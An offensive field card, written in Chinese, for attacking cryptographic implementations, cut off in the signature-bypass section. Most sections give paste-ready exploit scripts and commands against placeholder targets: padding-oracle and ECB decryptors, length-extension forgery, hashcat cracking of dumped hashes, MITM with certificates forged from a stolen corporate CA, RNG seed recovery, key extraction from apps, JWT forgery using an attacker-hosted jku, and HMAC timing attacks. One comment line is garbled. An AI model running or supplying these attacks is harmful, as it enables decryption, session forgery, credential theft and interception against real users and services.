# CRYPTO-ATTACKS — 密码学攻击作战卡

> **本卡定位**：实现层。不打算法，打用法——分组模式、填充校验、MAC 拼接、随机数、密钥管理、TLS 配置、证书校验、签名验证这八处落地缺陷。
> **本卡定位**：每节固定三件套——原理 3 行 / 可直接粘贴的命令或脚本 / 判据（怎么确认打中了）。原库缺卡四处已补齐：Padding Oracle 与填充预言 §1.3，长度扩展 §2.1，TLS 降级 §3.1。
> **本卡定位**：与 `../web-advanced/WEB-ADVANCED-TECHNIQUES.md` §23 分工——那边是 Web 面 JWT 通用链，本卡只写算法层差异点；JA3/JA4 伪装落地在 `../c2-covert/C2-COVERT-CHANNELS.md` §5.1，本卡只写构造与判定。

## 目录
1. 块加密模式 ECB / CBC 翻转 / Padding Oracle / IV / CTR nonce（§1.1–1.5）；哈希 长度扩展 / 碰撞 / 离线爆破 / 无盐（§2.1–2.4）
2. TLS 降级 / 压缩侧信道 / 校验缺陷 / JA3-JA4 / 企业 CA（§3.1–3.5）；随机数与密钥 弱 RNG / 硬编码 / KDF（§4.1–4.3）
3. 签名与 MAC JWT / HMAC 时序 / 验签绕过（§5.1–5.3）；非对称 RSA 实现错误 / ECDSA nonce / 长度门槛（§6.1–6.3）
4. 实战对照 业务缺陷清单 / 嗅探点（§7.1–7.2）；工具清单（§8）

## 一、块加密模式攻击

### 1.1 ECB 模式
**原理**
- ECB 把明文切 16 字节独立加密，相同明文块恒定产出相同密文块，块间零扩散。
- 攻击面两个：块相等泄露结构（重复、对齐、长度），对齐可控时逐字节回放（byte-at-a-time）。
- 服务端把 `secret || 攻击者输入` 交给 ECB 加密并回密文，明文被逐字节读出。
```python
import base64, requests
c = base64.b64decode("[B64_COOKIE]"); blks = [c[i:i+16] for i in range(0, len(c), 16)]
print(len(blks), "块，去重后", len(set(blks)))                        # 去重后 < 块数 → ECB 嫌疑
BLK, URL = 16, "http://[target]/api/enc"
enc = lambda pt: bytes.fromhex(requests.post(URL, data={"pt": pt.hex()}).text.strip())
assert len({enc(b"A"*64)[i:i+BLK] for i in range(0, 64, BLK)}) == 1   # 判据 A
known = b""
for _ in range(len(enc(b""))):
    pad  = b"A" * (BLK - 1 - len(known) % BLK)
    want = enc(pad)[len(known):len(known)+BLK]
    for b in range(256):
        if enc(pad + known + bytes([b]))[len(known):len(known)+BLK] == want:
            known += bytes([b]); break
print(known)                                                          # secret 明文
# 命令行对照：同明文两次加密结果一致 = 固定 key 无 IV 的 ECB
printf 'AAAAAAAAAAAAAAAA' | openssl enc -aes-128-ecb -K 00112233445566778899aabbccddeeff -nopad | xxd -p
```
**判据**
- 64 字节明文只产 1 种密文块 → ECB 成立；请求数 = 明文长度 × 256，4096 次读完 16 字节 secret。
- 实战面：加密 cookie（`uid=1001;role=user`）、`?tok=` token、记住我 cookie、License 文件、加密分享链接。

### 1.2 CBC 字节翻转（Bit Flipping）
**原理**
- CBC 解密 `P_i = D(C_i) XOR C_{i-1}`：改 `C_{i-1}` 第 k 字节，`P_i` 第 k 字节同步翻转，本块其余字节不动，`P_{i-1}` 整体乱码。
- 目标字段落在块 i、块 i-1 是垃圾或可牺牲字段时一次提交改值；IV 可控则 `P_1` 全可控。
- 常见目标：`role=user`、`id=1001`、`isAdmin=0`、`price=100`、序列化 `"vip":false`。
```python
import base64
BLK = 16
def flip(ct, off, old, new):          # off = 目标字节在明文中的偏移，改 C[off-BLK]
    assert len(old) == len(new) and off >= BLK
    out = bytearray(ct)
    for i, (o, n) in enumerate(zip(old.encode(), new.encode())):
        out[off - BLK + i] ^= o ^ n
    return bytes(out)
print(base64.b64encode(flip(base64.b64decode("[CT]"), [OFFSET], "user", "root")).decode())
# 提交：curl -s "http://[target]/api/me" -H "Cookie: auth=<上面输出>"  字段生效 = 翻转成功
```
**判据**
- 只翻 1 字节：目标字段变、其前一块乱码、后续各块字节完全一致 → CBC/XOR 结构确认（同时排除全程 MAC）。
- 偏移要对齐 16 字节块边界；服务端回"解密失败/填充错误"而非"参数无效" → 改走 §1.3。

### 1.3 CBC Padding Oracle
**原理**
- 解密后验填充，填充错与业务错两类响应可区分 → 攻击者得到 1 bit 预言：某块解密后填充是否成立。
- 从末字节往前逐字节，最多 255 次候选把 `D(C_i)` 每字节逼出，再 XOR 前一密文块得明文。
- 拿到中间值即可对任意块做加密，伪造 `id=1&role=admin` 不需要密钥。
```bash
git clone https://github.com/AonCyberLabs/PadBuster && cd PadBuster
perl padBuster.pl "http://[target]/item?c=" "3BsbG5kZXZpY2U%3D" 16 -cookies "PHPSESSID=[S]" -encoding 0 -error "Padding is invalid" -log pb.log
perl padBuster.pl "http://[target]/item?c=" "3BsbG5kZXZpY2U%3D" 16 -cookies "PHPSESSID=[S]" -encoding 0 -plaintext "id=1&role=admin&t=0" -cipher aes
perl padBuster.pl "http://[target]/api/dec" "3BsbG5kZXZpY2U=" 16 -post "data=3BsbG5kZXZpY2U%3D" -encoding 0 -error "InvalidPadding" -threads 1 -delay 200
python3 - <<'PY'
import requests
BLK, URL, CK = 16, "http://[target]/item", {"PHPSESSID": "[S]"}
def oracle(ct):
    r = requests.get(URL, params={"c": ct.hex()}, cookies=CK, timeout=10)
    return r.status_code != 500 and "Invalid padding" not in r.text
def decrypt(ct):
    out = b""
    for i in range(len(ct)//BLK - 1, 0, -1):
        prev, cur, inter = ct[(i-1)*BLK:i*BLK], ct[i*BLK:(i+1)*BLK], bytearray(BLK)
        for k in range(BLK-1, -1, -1):
            pad, c = BLK - k, bytearray(prev)
            for j in range(k+1, BLK): c[j] = inter[j] ^ pad
            for g in range(256):
                c[k] = g
                if not oracle(bytes(c) + bytes(cur)): continue
                if pad == 1:                                  # 0x01 假阳，翻前一位复核
                    c2 = bytearray(c); c2[k-1] ^= 0x01
                    if oracle(bytes(c2) + bytes(cur)): continue
                inter[k] = g ^ pad; break
            else: raise RuntimeError(f"block {i} byte {k}")
        out = bytes(x ^ y for x, y in zip(inter, prev)) + out
    return out
print(decrypt(bytearray(bytes.fromhex("[CT_HEX_WITH_IV]"))))
PY
```
**判据**
- 同一密文改 1 字节，响应分三类（500 / 200+自定义错 / 200+正常）且耗时差 ≥ 1 个数量级（20 次中位数）→ oracle 成立。
- padbuster 一块 16 字节约 4096 请求，`.log` 倒数计数归零即出明文；`-plaintext` 模式直接出 base64 伪造串。
- `-error` 串抓错时改 `-usebody`，或按 `Content-Length` 差异分类，同样成立。

### 1.4 IV 固定与可预测
**原理**
- CBC 首块用固定 IV（全 0、`key`、时间戳、自增 ID）→ 同明文同密文，首块等效 ECB。
- IV 可预测（= 用户 ID / 时间 / 常量）时，攻击者预先算好某账号首块密文，直接挪用替换。
- CTR/OFB/CFB 的计数器复用杀伤面更宽，见 §1.5。
```bash
for i in 1 2; do printf 'uid=1001&r=u' | openssl enc -aes-128-cbc -K 00112233445566778899aabbccddeeff -iv 00000000000000000000000000000000 -nopad | xxd -p; done
python3 - <<'PY'
import base64, time
c = base64.b64decode("[CT]")
print("首块:", c[:16].hex(), "| 全 0:", c[:16] == b"\0"*16)
print("首 4 字节当时间戳:", int.from_bytes(c[:4], "big"), "偏差(秒):", abs(int(time.time()) - int.from_bytes(c[:4], "big")))
PY
```
**判据**
- 同明文两次加密结果一致 → IV 固定；仅首块一致后续不同 → IV 固定且实现另混了计数。
- `iv=` 参数可传且服务端不校验 → 改 IV 控制 `P_1`；首块 hex 命中全 0、Unix 时间戳（偏差 < 3 天）、`md5(uid)` → 跨账号密文互换可用。

### 1.5 CTR 的 nonce 重用
**原理**
- CTR 用 `E(nonce||counter)` 当密钥流，明文与密钥流 XOR；nonce 复用 = 同一密钥流加密两段明文。
- `C1 XOR C2 = P1 XOR P2`，密钥流被消掉，只剩两明文异或，crib-drag 即出明文。
- GCM 同 nonce 复用还能恢复 GHASH 认证密钥 H，伪造任意密文的 tag（Forbidden Attack）。
```python
import base64
xor = lambda a, b: bytes(x ^ y for x, y in zip(a, b))
x = xor(base64.b64decode("[CT1]"), base64.b64decode("[CT2]"))    # = P1 ^ P2
print(xor(x[:16], b"role=user&id=1001"))                          # 已知 P1 前缀即泄 P2
for w in ["role=", "admin", "user=", "id=", '{"', '"id":', "token", "email", "@", "&"]:
    p = xor(x[:len(w)], w.encode())
    if all(32 <= ch < 127 for ch in p): print(repr(w), "->", repr(p))
# 判 nonce 复用：同明文两次提交密文相同 = 固定 nonce / 计数器重置
# for i in 1 2; do curl -s "http://[target]/api/enc?p=AAAAAAAAAAAAAAAA" | xxd -p; done
```
**判据**
- 两段密文等长、XOR 后出现大量可打印 ASCII 或业务词（`user=`、`{"id"`）→ nonce 复用成立。
- 密文前 8/12 字节在多实例、多次重启间完全相同 → 固定 nonce；硬编码 nonce 的 GCM 同明文两次 tag 也相同 → H 可恢复。

## 二、哈希类

### 2.1 长度扩展攻击（MD5 / SHA1 / SHA256）
**原理**
- MD5/SHA1/SHA256 是 Merkle–Damgård 结构，`hash(secret||data)` 的终态即签名；知道 digest 与 `len(secret)` 就能从该终态继续喂数据。
- 拼出 `secret||data||padding||extra`，新摘要与"服务端对整串重新求哈希"完全一致。
- 只在 `MAC = H(secret||msg)` 成立；`H(msg||secret)`、HMAC、带盐前缀都不成立。
```bash
apt install hashpump
hashpump -s 4b1e9c3a2d0f...c9 -d "user=guest" -a "&admin=1" -k 8          # 出 New signature / New data
hashpump -s 4b1e9c3a2d0f...c9 -d "user=guest" -a "&admin=1" -k 8 -b > payload.bin   # 二进制安全，\x00 不丢
hash_extender --data "user=guest" --secret-min 1 --secret-max 32 --append "&admin=1" --signature 4b1e...c9 --format md5 --out-data-format html
hash_extender --data "user=guest" --secret-min 1 --secret-max 32 --append "&admin=1" --signature [SHA1_SIG] --format sha1 --out-data-format html
curl -s "http://[target]/api/auth" --data-binary "data@payload.bin" -H "X-Sig: [NEW_SIG]"
```
**判据**
- 签名接口是 `md5(secret+data)` / `sha1(secret+data)` 形态（签名与数据分离传、无 HMAC 前缀标识、无时间戳）→ 可打。
- `hash_extender` 枚举 1–32 中恰好一组 200 且无签名错误 → 长度确认；追加参数被重复键逻辑吃掉时，改 `&admin=1&admin=1`、`?admin=1`、`;admin=1`、`[admin]=1`。

### 2.2 哈希碰撞的实际利用
**原理**
- 相同摘要两个不同文件：无害件（合同/PDF/镜像）被哈希锚定，恶意件（改金额、改 CN、加后门）同等通过。
- MD5 前缀碰撞秒级；chosen-prefix 碰撞（两个不同开头的 PDF/证书）用 UniColl 分钟级。
- 证书场景：CA 签过 A 的 MD5，攻击者造 B 与 A 同摘要，B 上的签名等同有效。
```bash
git clone https://github.com/corkami/collisions && cd collisions
python3 md5.py                                          # collision1.bin / collision2.bin（128 字节碰撞块）
./unicoll.sh [payload.pdf] [decoy.pdf] && md5sum out1.pdf out2.pdf      # 两个不同 PDF 同 MD5
python3 md5_prefix.py [prefix.bin]                      # chosen-prefix ; sha1sum shattered-1.pdf shattered-2.pdf                 # SHAttered 样本对账
openssl x509 -in leaf.pem -noout -text | grep -E "Signature Algorithm|MD5"   # 找 md5WithRSAEncryption 链
```
**判据**
- `md5sum` 两文件一致而 `cmp` 报差异 → 碰撞成立，差异必在 128 字节对齐的碰撞块内（改尾部不破坏碰撞）。
- 校验流程只比摘要不解析内容（文件分享、镜像站、备份去重、上传查重）→ 碰撞可用；证书链出现 `md5WithRSAEncryption` → 直接可打。

### 2.3 弱哈希的离线爆破
**原理**
- 快哈希（MD5/SHA1/SHA256/NTLM/LM）在 GPU 上每秒十亿级，口令空间小的库数小时出全量明文。
- 慢哈希（bcrypt/scrypt/argon2/PBKDF2 高迭代）把单次代价拉高 4–6 个数量级，成本随迭代数线性上升。
- 算法识别决定模式号，模式选错等于白跑（`-m 0` 打 bcrypt 一小时零命中）。
```bash
hashid -m '[HASH]'                                                   # 直接给模式号
hashcat -m 0    -a 0 md5.txt    rockyou.txt -O -w 4 -r rules/best64.rule
hashcat -m 100  -a 0 sha1.txt   rockyou.txt -O -w 4 -r rules/dive.rule
hashcat -m 1000 -a 0 ntlm.txt   rockyou.txt -O -w 4 -r rules/dive.rule
hashcat -m 1400 -a 0 sha256.txt rockyou.txt -O -w 4 ; hashcat -m 3000 -a 0 lm.txt rockyou.txt -O -w 4
hashcat -m 3200 -a 0 bcrypt.txt rockyou.txt -O -w 3                  # $2a$05$ 起 ; hashcat -m 10900 -a 0 pbkdf2.txt rockyou.txt -O -w 3                 # sha256:iter:salt:hash
hashcat -m 0 -a 3 md5.txt '?u?l?l?l?l?d?d?s' -i --increment-min 6 ; hashcat -m 0 -b ; hashcat -m 0 md5.txt --show
```
**判据**
- `hashcat -b -m [模式]` 拿速率，候选数 ÷ 速率 = 预估耗时；MD5 10 GH/s 下 rockyou+rules 数分钟走完。
- 库里有 `$2a$04$`（bcrypt cost 4）→ 同机可破；`$argon2id$m=65536` → 单机跑不动，转撞库（见 `../identity-entry/IDENTITY-ATTACK-ENTRY.md` §2.5）；`--show` 命中比 > 60% 直接进横向字典。

### 2.4 加盐缺失与彩虹表
**原理**
- 无盐：同口令产同摘要，一个库查表命中全站同口令用户。
- 固定盐/短盐（盐写进代码、全站共用常量）：按该盐预计算一次即通杀。
- 彩虹表换空间为时间，掩码长度 ≤ 10 的纯数字/小写有现成表；低算力设备 + 固定盐场景最有价值。
```bash
cut -d: -f2 dump.txt | sort | uniq -d | wc -l                      # > 0 → 重复摘要（无盐或同盐）
curl -s "https://md5.gromweb.com/?md5=[HASH]" | grep -i -A2 reverse ; rtgen md5 loweralpha-numeric 1 8 0 3800 33554432 0 ; rtsort *.rt ; rcrack . -h [HASH]
awk -F'[:$]' '{print $(NF-1)}' shadow.txt | sort | uniq -c | sort -rn | head -5   # 盐复用
```
**判据**
- `uniq -d` 出重复摘要 → 无盐，这批账号同口令，破一个得一片。
- 盐字段长度 < 8、或 1 个盐配 5 万账号 → 预计算一次通杀；破出明文与用户名、手机号后 6 位、`公司名+年份` 高度吻合 → 生成定制字典。

## 三、TLS/SSL

### 3.1 TLS 降级（POODLE / FREAK / LOGJAM）
**原理**
- POODLE：服务端仍接 SSLv3，SSLv3 的 CBC 填充只校验最后 1 字节，攻击者把自己的块当上一块，逐字节泄明文；降级靠客户端回退。
- FREAK：服务端接受 RSA_EXPORT 套件（512 位 RSA），中间人把 ClientHello 改成 EXPORT，逼出弱密钥后分解，再冒充服务端。
- LOGJAM：服务端用 1024 位或全网共用的 DH 参数，预计算一次即可解所有同参数握手。
```bash
./testssl.sh --quiet --severity LOW -p -U https://[host]          # SSLv3 offered / POODLE, SSL VULNERABLE / FREAK VULNERABLE / LOGJAM VULNERABLE, common prime with 512 bits
./testssl.sh --jsonfile out.json --quiet -U https://[host]; jq -r '.[]|.id+" "+.severity' out.json | grep -iE "poodle|freak|logjam"
python3 -m sslyze [host]:443 --json_out s.json; jq '.server_scan_results[0].scan_result.tls_compression' s.json
nmap -p 443 --script ssl-enum-ciphers,ssl-dh-params [host]        # | DH key size: 1024 bits / | Logjam: common prime
openssl s_client -connect [host]:443 -cipher EXPORT -tls1 </dev/null 2>&1 | grep -E "Cipher|alert" ; openssl s_client -connect [host]:443 -ssl3 </dev/null 2>&1 | grep -E "Protocol|Cipher"
```
**判据**
- testssl 出 `SSLv3 offered` + `POODLE, SSL VULNERABLE` → 明文可逐字节泄，1 字节 = 256 请求。
- `openssl -cipher EXPORT` 握手成功 → FREAK 可用，512 位模数交 `msieve`/`yafu` 分钟级分解；`DH key size: 512` 直接判死。

### 3.2 BEAST / CRIME / BREACH
**原理**
- BEAST：TLS 1.0 的 CBC 用可预测 IV（上一记录末块），让受害者在同连接连发请求，猜中目标块后逐字节比对。
- CRIME：TLS 层压缩 + 攻击者可控输入与 secret 同处一个压缩上下文，压缩后长度随猜测匹配而缩短。
- BREACH：同 CRIME 但打 HTTP gzip/deflate，前提三件——响应含 secret、有反射点、开启压缩。
```bash
openssl s_client -connect [host]:443 </dev/null 2>/dev/null | grep -i compression   # NONE=CRIME 不成立 / DEFLATE=可打
./testssl.sh --quiet -U https://[host] | grep -iE "CRIME|BEAST|BREACH"
./testssl.sh --quiet -p https://[host] | grep -E "TLS 1(\.0)?\b|TLSv1\.0"           # BEAST 前置：TLS1.0 + CBC
python3 - <<'PY'
import requests
URL, CK = "https://[target]/api/profile", "[SESSION]"
wire = lambda pad, g: len(requests.get(URL, params={"q": "A"*pad + g}, cookies=CK, stream=True).raw.read(decode_content=False))
base, abc, sec = min(wire(n, "") for n in range(20, 40)), "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ{}_-", ""
while len(sec) < 64:
    sc = {c: wire(20, sec + c) for c in abc}; best = min(sc, key=sc.get)
    if sc[best] >= base - 2: break                                   # 无台阶 = 到顶/噪声
    sec += best; print(len(sec), sec, flush=True)
PY
```
**判据**
- `Compression: DEFLATE` → CRIME 可打；`NONE` → 转 BREACH。BREACH 三件：`Content-Encoding: gzip`、响应含 CSRF token/会话串、参数被回显。
- 线长随 padding 单调、命中字符处出现 1–8 字节台阶 → 侧信道可用，单字符 ≤ 4096 请求；台阶不稳就随机化 `pad` 重测取中位数。

### 3.3 证书校验缺陷（不校主机名 / 不校链 / 过期不报）
**原理**
- 三类缺陷：不校验链（自签也过）、不校验主机名（CN/SAN 不匹配也过）、过期与吊销不报。
- 移动端高发：`TrustManager` 全放行、`HostnameVerifier` 返回 true、OkHttp `CertificatePinner` 只 pin 叶子证书。
- 三类叠齐后，DNS/ARP 劫持 + 任意自签证书即完成中间人，客户端零报错。
```bash
openssl s_client -connect [host]:443 -servername [host] -verify_return_error </dev/null 2>&1 | grep -E "Verify return code|issuer|subject"
#   Verify return code: 18 (self-signed certificate) → 链断
echo "1.2.3.4 [host]" >> /etc/hosts ; mitmproxy -p 443 --certs "[host]=mitm.pem" --set upstream_cert=false
openssl req -x509 -newkey rsa:2048 -nodes -keyout mitm.key -out mitm.crt -days 1 -subj "/CN=wrong.example" -addext "subjectAltName=DNS:wrong.example"
frida -U -f [pkg] -l trustall.js --no-pause        # hook 全部 checkServerTrusted / HostnameVerifier.verify → 空/true
```
**判据**
- 自签 + SAN 不匹配 + 已过期三件叠加，客户端仍正常收发 → 三类校验全缺。
- `Verify return code` 非 0 而业务正常 → 服务端链断、客户端不校；改 hosts 后仍通且 `mitmproxy` 日志有完整请求体 → 中间人成立，转 §3.5。

### 3.4 TLS 指纹（JA3 / JA4）
**原理**
- JA3 = MD5(`TLSVersion,Ciphers,Extensions,EllipticCurves,ECPointFormats`)，字段内 `-` 连接、字段间 `,`；客户端栈一变即变。
- JA4 = `t13d1516h2_<cipher_hash>_<ext_hash>`：协议族 + 版本 + SNI 有无 + 套件数 + 扩展数 + ALPN，再取套件/扩展列表 SHA256 截断，抗随机化。
- 检测侧用 JA3/JA4 判"是不是真浏览器"；攻击侧要两件事——读出自己当前指纹、伪造目标指纹。
```bash
curl -s https://tls.peet.ws/api/all | jq -r '.tls.ja3, .tls.ja3_hash, .tls.ja4, .http2.akamai' ; tshark -r cap.pcap -Y "tls.handshake.type==1" -T fields -e tls.handshake.version -e tls.handshake.ciphersuite -e tls.handshake.extension.type -e tls.handshake.extensions_supported_group
python3 -c "import hashlib;ja3=lambda v,c,e,cu,f:hashlib.md5(f'{v},{\"-\".join(map(str,c))},{\"-\".join(map(str,e))},{\"-\".join(map(str,cu))},{\"-\".join(map(str,f))}'.encode()).hexdigest();print(ja3(771,[4865,4866,4867,49195,49199],[0,11,10,13,43,51],[29,23,24],[0]))"
pip install curl_cffi && python3 -c "from curl_cffi import requests; print(requests.get('https://tls.peet.ws/api/all', impersonate='chrome120').json()['tls']['ja4'])"
# uTLS（Go）伪造：tls.UClient(conn, &tls.Config{ServerName:"[host]"}, tls.HelloChrome_120)
```
**判据**
- 同一代码多次连接 JA3 稳定不变、且与目标浏览器 JA3 不同 → 指纹可识别为脚本/框架。
- 目标规则命中 `cd08e31494f9531f560d64c695473da9`（Chrome 120 系）而 UA 是 Chrome、ALPN 只有 `http/1.1` → 头体不一致暴露；换代理后 JA3 变 = 指纹在客户端栈，可改。

### 3.5 中间人的证书伪造（企业 CA 滥用）
**原理**
- 企业把根证书下发到全部终端（组策略、`/system/etc/security/cacerts`、Windows 受信任根），该根能签任意域名且客户端全信任。
- 拿到企业 CA 私钥（ADCS 模板滥用、CA 备份、CA 主机失陷）→ 任意域名伪造证书，零告警。
- 无 CA 私钥时改用"链不校 + 任意根被信任"（§3.3）自签顶上。
```bash
certipy ca -backup -ca '[CA-NAME]' -username [u]@[dom] -password [p] -dc-ip [dc] ; certipy forge -ca-pfx '[CA].pfx' -upn administrator@[dom] -subject 'CN=administrator'
openssl req -new -newkey rsa:2048 -nodes -keyout mitm.key -out mitm.csr -subj "/CN=[host]"
openssl x509 -req -in mitm.csr -CA corp-root.crt -CAkey corp-root.key -CAcreateserial -out mitm.crt -days 365 -sha256 -extfile <(printf "subjectAltName=DNS:[host],DNS:*.[host]\nextendedKeyUsage=serverAuth")
cat mitm.key mitm.crt > mitm.pem ; mitmproxy --mode transparent --certs "[host]=mitm.pem" --ssl-insecure -p 443
```
**判据**
- 终端信任库存在非公有 CA（`certlm.msc` / `security find-certificate -a` 里 issuer 为公司名）→ 该根可签任意域名。
- `curl -v` 显示 `issuer: CN=[Corp] Root CA` 且无告警，或 `openssl verify -CAfile corp-root.crt mitm.crt` 通过 → 伪造生效，可长期复用。

## 四、随机数与密钥

### 4.1 弱随机数
**原理**
- 非 CSPRNG（PHP `mt_rand`、Java `java.util.Random`、Python `random`、JS `Math.random`、C `rand()`）由 32/48 位线性状态推进，观测足够输出即可反推。
- 时间戳种子（`srand(time(0))`、`new Random(System.currentTimeMillis())`）种子空间 = 秒级窗口，几百次穷举走完。
- 用在 token、验证码、重置链接、订单号、临时密码、AES key/IV 上时，随机性就是唯一的安全边界。
```bash
git clone https://github.com/openwall/php_mt_seed && cd php_mt_seed && make && ./php_mt_seed 1234567890   # 出候选 seed
php -r 'mt_srand([SEED]); for($i=0;$i<10;$i++) echo mt_rand(),"\n";'        # 复现后续输出
pip install randcrack && python3 -c "from randcrack import RandCrack; rc=RandCrack(); [rc.submit(x) for x in [OUTS_624]]; print(rc.predict_getrandbits(32), rc.predict_randrange(100000,999999))"
git clone https://github.com/PwnFunction/v8-randomness-predictor && cd v8-randomness-predictor && pip install -r requirements.txt
python3 predictor.py --sequence 0.3141592,0.2718281,0.1618033,0.1414213,0.5772156
python3 -c "import random,time;tok='[TOKEN]';[print('seed',t) or exit() for t in range(int(time.time())-86400,int(time.time())+1) if (random.seed(t) or ''.join(random.choice('0123456789abcdef') for _ in range(len(tok)))==tok)]"
```
**判据**
- 同一接口连续两次 token 出现可预测关系（固定差分、递增、低位恒定）→ 非 CSPRNG；同秒内两次请求 token 相同 → 种子可枚举。
- MT19937 恢复：624 个 32 位样本后预测命中率 100%；`mt_rand(100000,999999)` 类订单号/邀请码通杀。

### 4.2 密钥硬编码
**原理**
- key/IV/HMAC secret 落在源码、`strings`、资源文件、`BuildConfig`、前端 bundle、固件分区里，客户端能完整取回。
- 移动端加壳后 key 仍在运行时出现在内存与 `javax.crypto.spec.SecretKeySpec` 参数里。
- 取到 key 后，服务端"加密的"参数、License、离线包全部可读可造。
```bash
apktool d -f app.apk -o out
grep -rInE "(AES|DES|RSA|HmacSHA256|SecretKeySpec|IvParameterSpec|Cipher\.getInstance)" out/smali | head -40 ; grep -rInE "(key|secret|iv|salt|password)[\"']?[[:space:]]*[=:][[:space:]]*\"[A-Za-z0-9+/=]{6,}\"" out/res out/assets out/smali | head -40
strings -n 8 out/lib/arm64-v8a/libnative.so | grep -E "^[A-Za-z0-9+/]{32,}={0,2}$"
strings -n 20 out/lib/arm64-v8a/libnative.so | grep -E "BEGIN (RSA|EC|OPENSSH|PRIVATE)"
binwalk -e firmware.bin && grep -rInE "BEGIN [A-Z ]*PRIVATE KEY" _firmware.bin.extracted/
grep -oE "(AES|aes|CryptoJS|sm4)[^;]{0,80}(key|iv)[[:space:]]*[:=][[:space:]]*['\"][^'\"]{8,}" app.bundle.js ; grep -oE "[A-Za-z0-9+/]{32,}={0,2}" app.bundle.js | sort -u | head -50
gitleaks detect --source . -v --report-format json --report-path leaks.json ; trufflehog filesystem . --only-verified
openssl enc -d -aes-256-cbc -K [HEXKEY] -iv [HEXIV] -in cipher.bin -nopad | xxd | head      # 试解
```
**判据**
- 取出的 key 能解出服务端下发的密文、或能重算出服务端签名 → 硬编码成立，任意参数可伪造。
- `strings` 的 32/48/64 位 base64 串当 AES-128/192/256 key 逐一试解（`-K` 收 hex，先 `xxd -p` 转）；`gitleaks --only-verified` 通过 → 密钥活着。

### 4.3 密钥派生缺陷
**原理**
- KDF 的作用是把低熵口令拉高单次代价；迭代次数（PBKDF2）/cost（bcrypt）/内存（argon2）过低等价裸哈希。
- 盐复用：全站一个 salt、或盐 = 用户名改后缀，预计算一次通杀；盐缺失则彩虹表直查。
- 派生结果截断到 8 字节、或 `md5(password)` 直接当 AES key，把口令熵原封不动搬进密钥空间。
```bash
grep -oE '\$2[aby]\$[0-9]{2}\$' shadow.txt | sort -u
grep -oE '\$argon2(id|i|d)\$v=[0-9]+\$m=[0-9]+,t=[0-9]+,p=[0-9]+' shadow.txt | sort -u
grep -oE '\$pbkdf2-sha256\$[0-9]+\$' shadow.txt | sort -u
python3 -c "import hashlib,time;t=time.time();[hashlib.pbkdf2_hmac('sha256',b'pw',b'salt',[ITER]) for _ in range(10)];print((time.time()-t)/10)"
awk -F'[:$]' '{print $(NF-1)}' shadow.txt | sort | uniq -c | sort -rn | head -5 ; hashcat -m 10900 -a 0 pbkdf2.txt rockyou.txt -O -w 4
```
**判据**
- bcrypt cost ≤ 4、PBKDF2 迭代 < 10000、argon2 `m` < 19 MiB → 单机可跑，进爆破。
- 盐去重后唯一值数 << 用户数（1 盐配 5 万账号）→ 盐复用成立；派生密钥 8 字节或 `md5(pw)` 当 key → 字典即密钥字典。

## 五、签名与 MAC

### 5.1 JWT
**原理**
- 验签缺陷四类：签名不验（`alg:none`）、密钥太弱（HS256 小秘密可爆破）、`kid`/`jku`/`x5u` 被指到任意位置、算法族混用（RS256 公钥当 HS256 密钥）。
- 头部全部客户端可控，服务端按 `alg` 选算法、按 `kid` 取密钥，两处都是注入点。
- 与 `../web-advanced/WEB-ADVANCED-TECHNIQUES.md` §23 的差异点在本节判据第三条。
```bash
git clone https://github.com/ticarpi/jwt_tool && cd jwt_tool
python3 jwt_tool.py [JWT] -X a                                   # alg:noneï¼å  -I -pc role -pv admin æ¹ claim
python3 jwt_tool.py [JWT] -C -d /usr/share/wordlists/rockyou.txt  # 弱密钥；hashcat -m 16500 jwt.txt rockyou.txt -a 0 -O 同效
python3 jwt_tool.py [JWT] -X k -pk pub.pem -I -pc role -pv admin  # 算法混淆
python3 jwt_tool.py [JWT] -I -hc kid -hv "../../../../dev/null" -S hs256 -p ""
python3 jwt_tool.py [JWT] -I -hc kid -hv "x' UNION SELECT 'secret'-- -"
python3 jwt_tool.py [JWT] -X s -ju "https://[attacker]/jwks.json"
python3 -c "import base64,json;b=lambda o:base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b'=').decode();print(b({'alg':'RS256','jku':'https://[attacker]/jwks.json'})+'.'+b({'sub':'admin','role':'admin','exp':9999999999})+'.'+'[SIG]')"
```
**判据**
- 服务端接受 `alg:none`（含 `None`/`NONE`/`nOnE` 变体）→ 任意 claim；HS256 用公钥验签通过（`-X k` 后 200）→ 算法族混用成立。
- `kid` 指 `/dev/null` 验签通过（空密钥）或报文件不存在 → `kid` 进文件/命令/查询；此时不必动 `alg`，改 `kid` 引用已知内容（`/proc/self/environ`）比 web-advanced 的 `jku` 链少一步。
- 爆破出 `secret`/`changeme`/`jwtsecret`/`[域名]123` → 直接签 `role=admin`。

### 5.2 HMAC 时序攻击
**原理**
- 逐字节比较的 `==`/`memcmp` 在首个不匹配字节处提前返回，比较时长与匹配前缀长度成正比。
- 每字节 256 个候选，命中者多耗一个字节比较时间；网络抖动靠中位数 + 重复采样压掉。
- 只在比较函数非恒定时间、且能高频提交时成立；`hmac.compare_digest` 类实现不成立。
```python
import requests, statistics, time, string
URL, HDR, SIG_LEN, NOISE = "http://[target]/api/verify", "X-Signature", 32, 0.00002
def t(sig, n=300):
    xs = []
    for _ in range(n):
        t0 = time.perf_counter(); requests.get(URL, headers={HDR: sig}, timeout=5); xs.append(time.perf_counter() - t0)
    return statistics.median(xs)
found = ""
while len(found) < SIG_LEN:
    base = t(found + "0" * (SIG_LEN - len(found)))
    d = {c: t(found + c + "0" * (SIG_LEN - len(found) - 1)) - base for c in string.hexdigits.lower()[:16]}
    best, bestd = max(d, key=d.get), max(d.values())
    if bestd < 3 * NOISE:                                        # 信号塌陷：抬噪声底后重测该位
        NOISE = max(NOISE, t(found + "0" * (SIG_LEN - len(found)), 600) / 3); continue
    found += best; print(len(found), found, f"{bestd*1e6:.1f}us", flush=True)
print("签名前缀:", found)
```
**判据**
- 正确前缀字节相对基线的中位数差 > 3σ（σ 由同候选 300 次自估），重复 3 轮同一位仍是同字符 → 信号真实。
- 差值随前缀增长线性放大（每字节多一次比较）→ 比较函数逐步返回，非恒定时间；32 字节签名 ≈ 32 × 16 × 300 请求。

### 5.3 签名验证绕过
**原理**
- 只验"算法名对不对"不验"密钥来源"：客户端指定 `alg`，服务端按名字加载验证器，RS256 改 HS256 即用公钥当密钥。
- 只验"签名存在"不验"签名属于本消息"：交换两条消息的签名、签名与 body 分离传输、payload 尾部加重复键。
- 只验"叶子证书"不 pin 链：换一张同 CN 的自签证书即通过。
```bash
python3 jwt_tool.py [JWT] -X k -pk pub.pem                       # 换算法族
